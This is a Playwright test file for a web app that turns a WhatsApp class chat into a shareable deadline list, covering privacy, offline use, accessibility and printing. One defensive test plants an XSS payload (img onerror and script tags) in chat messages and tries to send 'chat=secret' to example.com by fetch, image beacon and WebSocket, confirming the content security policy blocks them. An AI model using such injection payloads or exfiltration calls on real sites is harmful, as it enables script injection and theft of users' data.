// Opens the real page in Chrome and does what a class rep and a classmate would do with it.
// Needs Google Chrome and `npm install --no-save playwright-core`. Without them these tests are skipped,
// except on GitHub, where a missing browser counts as a failure.
import test, { after } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import { inflateRawSync } from 'node:zlib';
import { createRequire } from 'node:module';
import { serve } from './serve.mjs';
import { qrLink } from '../js/core/board.js';

let chrome = null, browser = null, why = '';
try {
  const { chromium } = createRequire(import.meta.url)('playwright-core');
  chrome = await chromium.launchServer({ channel: 'chrome', headless: true });
  browser = await chromium.connect(chrome.wsEndpoint());
} catch (e) { why = e.message.split('\n')[0]; if (process.env.CI) throw e; }
const site = browser ? await serve() : null;
after(() => { site?.close(); chrome?.kill(); });
const check = (name, body) => test(name, { skip: browser ? false : `no browser here: ${why}`, timeout: 60000 }, body);

// ---------- helpers ----------
const CHAT = fs.readFileSync(new URL('../sample/cse-b.txt', import.meta.url), 'utf8');
const india = (d, h) => new Date(Date.UTC(2026, 11, d, h) - 5.5 * 3600000);
const MONDAY = india(14, 20), THURSDAY = india(17, 9);
const before = (day) => { const lines = CHAT.split(/\r?\n/), i = lines.findIndex((l) => l.startsWith(`${day}/12/26`)); return lines.slice(0, i < 0 ? undefined : i).join('\n'); };
const file = (text, name = 'WhatsApp Chat with CSE B, 3rd year.txt') => ({ name, mimeType: 'text/plain', buffer: Buffer.from(text) });

async function visit({ now = THURSDAY, phone = false, dark = false, width = phone ? 390 : 1280, height = phone ? 844 : 860 } = {}) {
  const context = await browser.newContext({ viewport: { width, height }, hasTouch: phone, isMobile: phone, colorScheme: dark ? 'dark' : 'light', timezoneId: 'Asia/Kolkata', locale: 'en-IN', reducedMotion: 'reduce', acceptDownloads: true });
  const problems = [], outside = [];
  await context.route((url) => url.origin !== new URL(site.url).origin, (route) => { outside.push(route.request().url()); return route.abort(); });
  await context.addInitScript(() => { if (navigator.clipboard) navigator.clipboard.writeText = async (t) => { window.copied = t; }; window.print = () => {}; });
  const page = await context.newPage();
  page.setDefaultTimeout(10000);
  page.on('console', (m) => { if (['error', 'warning'].includes(m.type())) problems.push(m.text()); });
  page.on('pageerror', (e) => problems.push(e.message));
  await page.clock.setFixedTime(now);
  return { page, context, problems, outside };
}
// The page forbids code made from text, which is how the usual waiting works, so this asks again and again instead
async function until(page, what, ms = 10000) {
  for (const end = Date.now() + ms; Date.now() < end; await new Promise((ok) => setTimeout(ok, 40))) if (await page.evaluate(what).catch(() => false)) return;
  throw new Error(`waited too long for ${what}`);
}
const mapReady = (page) => until(page, () => /412/.test(document.getElementById('map-note').textContent));
const workerReady = (page) => until(page, () => navigator.serviceWorker.controller?.state === 'activated');
const showing = (page, view) => page.waitForSelector(`body[data-view=${view}]`);
const titles = (page) => page.$$eval('#list > .day .name', (list) => list.map((n) => n.textContent));
async function openChat(page, text) { await page.goto(site.url); await page.setInputFiles('#file', file(text)); await showing(page, 'maker'); }
async function makeLink(page) {
  await page.click('#share');
  await page.click('dialog [data-do=copy]');
  await until(page, () => !!window.copied);
  const link = await page.evaluate(() => window.copied);
  await page.keyboard.press('Escape');
  return link;
}
async function calendar(page) {
  const [saved] = await Promise.all([page.waitForEvent('download'), page.click('#ics')]);
  const parts = []; for await (const part of await saved.createReadStream()) parts.push(part);
  const text = Buffer.concat(parts).toString().replace(/\r\n /g, '');
  return new Map(text.split('BEGIN:VEVENT').slice(1).map((e) => [/SUMMARY:(.*)/.exec(e)[1].trim(), { id: /UID:(.*)/.exec(e)[1].trim(), start: /DTSTART[^:]*:(.*)/.exec(e)[1].trim() }]));
}
// The same two links serve several tests: Monday evening's list, and Thursday morning's
let made = null;
const links = () => (made ||= (async () => {
  const rep = await visit({ now: MONDAY });
  await openChat(rep.page, before('15'));
  const first = { link: await makeLink(rep.page), titles: await titles(rep.page), events: await calendar(rep.page) };
  await rep.page.clock.setFixedTime(THURSDAY);
  await rep.page.goto('about:blank');
  await openChat(rep.page, before('18'));
  const second = { link: await makeLink(rep.page), titles: await titles(rep.page), events: await calendar(rep.page) };
  await rep.context.close();
  return { first, second, problems: rep.problems, outside: rep.outside };
})());

// ---------- the tests ----------
check('the home page opens without errors, outside requests or sideways scrolling', async () => {
  const { page, context, problems, outside } = await visit();
  for (const width of [320, 390, 768, 1280]) {
    await page.setViewportSize({ width, height: 800 });
    await page.goto(site.url);
    await mapReady(page);
    assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), `scrolls sideways at ${width}`);
  }
  assert.match(await page.textContent('#net'), /: 0\.$/);
  assert.deepEqual([problems, outside], [[], []]);
  await context.close();
});

check('the class link holds the dates, and no names or messages', async () => {
  const { second } = await links();
  const { page, context, problems, outside } = await visit({ phone: true });
  await page.goto(second.link);
  await showing(page, 'class');
  assert.deepEqual(await titles(page), second.titles);
  assert.ok(second.titles.length > 12);
  const packed = second.link.split('#b=')[1], inside = packed[0] === 'z' ? inflateRawSync(Buffer.from(packed.slice(1), 'base64url')).toString() : Buffer.from(packed.slice(1), 'base64url').toString();
  const shown = `${inside}\n${await page.innerText('main')}`;
  const said = before('18').split(/\r?\n/).map((l) => /^[^-]+- ([^:]+): (.*)$/.exec(l)).filter(Boolean);
  const people = [...new Set(said.flatMap((m) => m[1].replace(/\(.*?\)|\b(?:Dr|Prof|Mr|Ms|Mrs)\./g, '').trim().split(/\s+/)))].filter((w) => w.length > 3);
  assert.ok(people.length > 10);
  assert.deepEqual(people.filter((p) => new RegExp(`\\b${p}\\b`, 'i').test(shown)), []);
  assert.deepEqual(said.map((m) => m[2]).filter((t) => t.length > 34 && shown.includes(t)), []);
  // The QR code holds the list as digits. After scanning, the address becomes the short link again.
  await page.goto('about:blank'); await page.goto(qrLink(second.link)); await showing(page, 'class');
  assert.equal(page.url(), second.link);
  assert.deepEqual(await titles(page), second.titles);
  assert.ok(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth));
  assert.deepEqual([problems, outside], [[], []]);
  await context.close();
});

check('a second link tells each classmate what changed since they last looked', async () => {
  const { first, second } = await links();
  const { page, context } = await visit({ now: MONDAY, phone: true });
  await page.goto(first.link); await showing(page, 'class');
  assert.ok(await page.isHidden('#news'));
  await page.clock.setFixedTime(THURSDAY);
  await page.goto('about:blank'); await page.goto(second.link); await showing(page, 'class');
  const news = await page.innerText('#news');
  assert.match(news, /^6 changes since you looked on Mon 14 Dec/);
  for (const line of ['New: TOC assignment 2 is due Thu 17 Dec.', 'TOC class (Thu 17 Dec) is cancelled.', 'CN review 1 moved from Wed 16 Dec to Fri 18 Dec, 2 pm.']) assert.ok(news.includes(line), line);
  await page.goto('about:blank'); await page.goto(first.link); await showing(page, 'class');
  assert.match(await page.innerText('#news'), /^This is an older list/);
  await context.close();
});

check('a date that moves keeps its calendar entry', async () => {
  const { first, second, problems, outside } = await links();
  const a = first.events.get('CN review 1'), b = second.events.get('CN review 1');
  assert.equal(a.id, b.id);
  assert.deepEqual([a.start.slice(0, 8), b.start], ['20261216', '20261218T140000']);
  assert.deepEqual([problems, outside], [[], []]);
});

check('choices, ticks and answers on the classmate\'s page', async () => {
  const { second } = await links();
  const { page, context, problems } = await visit();
  await page.goto(second.link); await showing(page, 'class');
  const all = (await titles(page)).length;
  await page.click('#pick button:has-text("Batch 2")');
  assert.equal((await titles(page)).length, all - 1);
  assert.match(await page.innerText('[data-fold=other] summary'), /Not for you \(1\)/);
  await page.click('.tick[aria-label="Done: Library dues"]');
  assert.match(await page.innerText('[data-fold=done] summary'), /Done \(1\)/);
  await page.fill('#q', 'when is cn review?'); await page.keyboard.press('Enter');
  assert.match(await page.innerText('#answer'), /CN review 1 is on Fri 18 Dec, 2 pm/);
  await page.fill('#q', 'when is the chemistry viva?'); await page.keyboard.press('Enter');
  assert.doesNotMatch(await page.innerText('#answer'), /chemistry viva is/i);
  await page.reload(); await showing(page, 'class');
  assert.equal((await titles(page)).length, all - 2, 'the choice and the tick are remembered on this device');
  assert.deepEqual(problems, []);
  await context.close();
});

check('it keeps working with no internet after the first visit', async (t) => {
  const { second } = await links();
  const { page, context } = await visit({ phone: true });
  await page.goto(site.url);
  await workerReady(page);
  site.cut(true);
  t.after(() => site.cut(false));
  await context.setOffline(true);
  assert.equal(await page.evaluate(() => fetch('LICENSE').then((r) => r.ok, () => false)), false, 'really offline');
  await page.reload();
  await page.click('#sample'); await showing(page, 'maker');
  assert.ok((await titles(page)).length > 12);
  await page.goto('about:blank'); await page.goto(second.link); await showing(page, 'class');
  assert.deepEqual(await titles(page), second.titles);
  await context.close();
});

check('a chat sent from Android\'s share menu opens by itself', async () => {
  const { page, context } = await visit({ phone: true });
  await page.goto(site.url);
  await workerReady(page);
  // What Android does: a form with the file is posted to the address in the manifest
  await page.evaluate(async (text) => {
    const share = (await (await fetch('manifest.webmanifest')).json()).share_target;
    const form = Object.assign(document.createElement('form'), { method: share.method, enctype: share.enctype, action: share.action });
    const input = Object.assign(document.createElement('input'), { type: 'file', name: share.params.files[0].name });
    const box = new DataTransfer(); box.items.add(new File([text], 'WhatsApp Chat with CSE B.txt', { type: 'text/plain' }));
    input.files = box.files; form.append(input); document.body.append(form); form.submit();
  }, before('18'));
  await showing(page, 'maker');
  assert.match(await page.innerText('#crumb'), /CSE B/);
  assert.ok((await titles(page)).length > 12);
  assert.deepEqual(await page.evaluate(() => caches.keys().then((k) => k.filter((x) => x === 'noticed-shared'))), [], 'the shared file is not kept');
  await context.close();
});

check('a message cannot run code, and nothing can be sent to another site', async () => {
  const { page, context, outside } = await visit();
  const evil = '<img src=x onerror="window.hacked=1"><script>window.hacked=1</script>';
  await openChat(page, `16/12/26, 9:00 am - Priya (CR): DBMS ${evil} record due 18 Dec\n16/12/26, 9:01 am - ${evil}: Submit the OS record ${evil} by 19 Dec\n16/12/26, 9:02 am - Priya (CR): Bring ${evil} tomorrow`);
  await page.click('.it summary');
  await page.click('#share'); await page.waitForSelector('dialog[open]');
  assert.deepEqual(await page.evaluate(() => [window.hacked, document.querySelectorAll('#list img, #list script, dialog img, dialog script').length]), [undefined, 0]);
  const tried = await page.evaluate(async () => {
    const blocked = []; addEventListener('securitypolicyviolation', (e) => blocked.push(e.effectiveDirective));
    const sent = await fetch('https://example.com/?chat=secret').then(() => true, () => false);
    const beacon = new Image(); beacon.src = 'https://example.com/pixel?chat=secret'; document.body.append(beacon);
    try { new WebSocket('wss://example.com/'); } catch { /* also blocked */ }
    await new Promise((ok) => setTimeout(ok, 300));
    return { sent, blocked: [...new Set(blocked)].sort() };
  });
  assert.deepEqual(tried, { sent: false, blocked: ['connect-src', 'img-src'] });
  assert.deepEqual(outside, []);
  await context.close();
});

check('the whole page works from the keyboard', async () => {
  const { page, context } = await visit();
  await page.goto(site.url);
  await mapReady(page);
  await page.keyboard.press('Tab');
  assert.equal(await page.evaluate(() => document.activeElement.className), 'skip');
  await page.focus('#map');
  await page.keyboard.press('ArrowRight'); await page.keyboard.press('ArrowRight');
  assert.ok(await page.isVisible('#tip'));
  assert.match(await page.getAttribute('#map', 'aria-valuetext'), /Dec|Nov/);
  await page.keyboard.press('Enter'); await showing(page, 'maker');
  await page.focus('#share'); await page.keyboard.press('Enter');
  await page.waitForSelector('dialog[open]');
  await page.keyboard.press('Escape');
  assert.deepEqual(await page.evaluate(() => [document.querySelector('dialog').open, document.activeElement.id]), [false, 'share']);
  const unnamed = await page.$$eval('button, input, a, textarea, summary', (all) => all.filter((x) => x.offsetParent && !(x.textContent.trim() || x.getAttribute('aria-label') || x.labels?.length)).map((x) => x.outerHTML.slice(0, 90)));
  assert.deepEqual(unnamed, []);
  await context.close();
});

// Text against its background: 4.5 to 1 is the level the accessibility guidelines ask for
const faint = () => {
  const canvas = document.createElement('canvas').getContext('2d', { willReadFrequently: true });
  const rgb = (c) => { canvas.clearRect(0, 0, 1, 1); canvas.fillStyle = c; canvas.fillRect(0, 0, 1, 1); return [...canvas.getImageData(0, 0, 1, 1).data]; };
  const light = (c) => { const [r, g, b] = c.map((v) => { const x = v / 255; return x <= 0.04045 ? x / 12.92 : ((x + 0.055) / 1.055) ** 2.4; }); return 0.2126 * r + 0.7152 * g + 0.0722 * b; };
  const root = getComputedStyle(document.documentElement), out = [];
  const behind = (el) => {
    for (let e = el; e; e = e.parentElement) {
      if (e.classList.contains('hl')) return rgb(root.getPropertyValue(e.classList.contains('pink') ? '--change' : e.classList.contains('blue') ? '--ask' : '--todo'));
      const c = rgb(getComputedStyle(e).backgroundColor);
      if (c[3] === 255) return c;
    }
    return [255, 255, 255, 255];
  };
  const walk = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
  for (let n = walk.nextNode(); n; n = walk.nextNode()) {
    const el = n.parentElement;
    if (!n.data.trim() || !el.checkVisibility({ opacityProperty: true, visibilityProperty: true }) || el.closest('.is-done, .is-off, .out, script, .skip')) continue;
    const a = light(rgb(getComputedStyle(el).color).slice(0, 3)), b = light(behind(el).slice(0, 3)), ratio = (Math.max(a, b) + 0.05) / (Math.min(a, b) + 0.05);
    if (ratio < 4.5) out.push(`${n.data.trim().slice(0, 40)}: ${ratio.toFixed(2)}`);
  }
  return [...new Set(out)];
};
check('text stays readable in light and dark, and buttons are big enough for a thumb', async () => {
  const { second } = await links();
  for (const dark of [false, true]) {
    const { page, context } = await visit({ dark, phone: true });
    await page.goto(site.url);
    await mapReady(page);
    assert.deepEqual(await page.evaluate(faint), [], `home, ${dark ? 'dark' : 'light'}`);
    await page.click('#sample'); await showing(page, 'maker');
    assert.deepEqual(await page.evaluate(faint), [], `list, ${dark ? 'dark' : 'light'}`);
    await page.goto('about:blank'); await page.goto(second.link); await showing(page, 'class');
    assert.deepEqual(await page.evaluate(faint), [], `class link, ${dark ? 'dark' : 'light'}`);
    const small = await page.$$eval('.btn, .chips button, .tick, .it summary', (all) => all.filter((b) => b.offsetParent && b.getBoundingClientRect().height < 40).map((b) => `${b.textContent.trim().slice(0, 30)}: ${Math.round(b.getBoundingClientRect().height)}`));
    assert.deepEqual(small, []);
    await context.close();
  }
});

check('the notice for the classroom door fits on one sheet, and the list prints without the buttons', async () => {
  const { page, context } = await visit();
  await openChat(page, before('18'));
  const sheets = async () => (await page.pdf({ format: 'A4' })).toString('latin1').match(/\/Type\s*\/Page\b(?!s)/g).length;
  assert.ok(await sheets() <= 3);
  await page.emulateMedia({ media: 'print' });
  assert.deepEqual(await page.evaluate(() => ['.side', '.map', '.dock', '.tick'].filter((s) => document.querySelector(s).checkVisibility())), []);
  await page.emulateMedia({ media: null });
  await page.click('#share'); await page.click('dialog [data-do=print]');
  assert.equal(await sheets(), 1);
  await context.close();
});
